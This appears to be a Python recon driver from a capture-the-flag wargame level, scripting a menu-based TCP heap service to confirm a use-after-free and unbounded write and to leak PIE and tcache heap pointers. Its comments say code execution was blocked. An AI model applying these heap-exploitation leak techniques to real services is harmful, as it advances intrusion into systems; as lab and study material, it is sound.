#!/usr/bin/env python3
# =============================================================================
# OverRide - level10 (wintermute)  --  black-box recon driver
# =============================================================================
# wintermute is a FORKING TCP service on :4245 running as flag10
# (/opt/override/wintermute, mode 0700 flag10 -> we cannot read the binary or
# any source).  This script is the menu driver used to map the protocol and the
# heap primitives by interaction alone.  See walkthrough.md for the findings.
#
#   Menu:  1)spawn 2)sever 3)inscribe 4)probe 5)merge 6)quit
#
#   Confirmed primitives (black-box):
#     spawn(slot)        : nodes[slot] = malloc(48); node[0:8]=default_handler;
#                          node[8:48]=0   (slots 0..15 only, strict bounds)
#     sever(slot)        : free(nodes[slot])  WITHOUT clearing -> use-after-free
#     inscribe(slot,buf) : read(fd, nodes[slot], len(buf))  from offset 0,
#                          length UNBOUNDED -> can overwrite node[0] and overflow
#     probe(slot)        : write(fd, nodes[slot], 48)  -> read/leak (incl. UAF)
#     merge              : calls a GLOBAL function pointer (NOT a node handler)
#
#   Leaks obtained:
#     - probe(fresh node)  -> node[0] = default handler = (binary base + off)   [PIE ptr, 0x55..]
#     - sever(x); probe(x) -> node[0] = tcache fd = (chunk_addr >> 12)          [heap base]
#
#   Blocker: every code-exec path needs win()/global offsets (the binary, which
#   is unreadable) and no libc pointer is reachable (all leaks are 0x55.. = the
#   PIE image / brk heap; a libc leak would be 0x7f..), and the fixed 16 x 0x40
#   allocator rules out the usual unsorted-bin libc disclosure.  See walkthrough.
# =============================================================================
import socket
import sys
import time

HOST, PORT = '172.20.10.2', 4245


class Wintermute:
    def __init__(self, host=HOST, port=PORT):
        self.s = socket.create_connection((host, port))
        self.s.settimeout(0.8)
        self.recv()

    def recv(self):
        out = b''
        try:
            while True:
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                out += chunk
        except socket.timeout:
            pass
        return out

    def _menu(self, choice):
        self.s.sendall(('%d\n' % choice).encode())
        time.sleep(0.1)

    def spawn(self, slot):
        self._menu(1); self.recv()
        self.s.sendall(('%d\n' % slot).encode()); time.sleep(0.1); self.recv()

    def sever(self, slot):
        self._menu(2); self.recv()
        self.s.sendall(('%d\n' % slot).encode()); time.sleep(0.1); self.recv()

    def inscribe(self, slot, data):
        self._menu(3); self.recv()
        self.s.sendall(('%d\n' % slot).encode()); time.sleep(0.05); self.recv()
        self.s.sendall(('%d\n' % len(data)).encode()); time.sleep(0.05); self.recv()
        self.s.sendall(data); time.sleep(0.1); self.recv()

    def probe(self, slot):
        self._menu(4); self.recv()
        self.s.sendall(('%d\n' % slot).encode()); time.sleep(0.1)
        resp = self.recv()
        return resp.split(b'trace: ', 1)[1][:48] if b'trace: ' in resp else b''

    def merge(self):
        self._menu(5); self.recv()


def demo():
    w = Wintermute()
    w.spawn(0)
    handler = int.from_bytes(w.probe(0)[:8], 'little')
    print('default handler (PIE ptr) = %#x' % handler)
    w.sever(0)
    heap_fd = int.from_bytes(w.probe(0)[:8], 'little')
    print('tcache fd (heap >> 12)    = %#x' % heap_fd)


if __name__ == '__main__':
    demo()
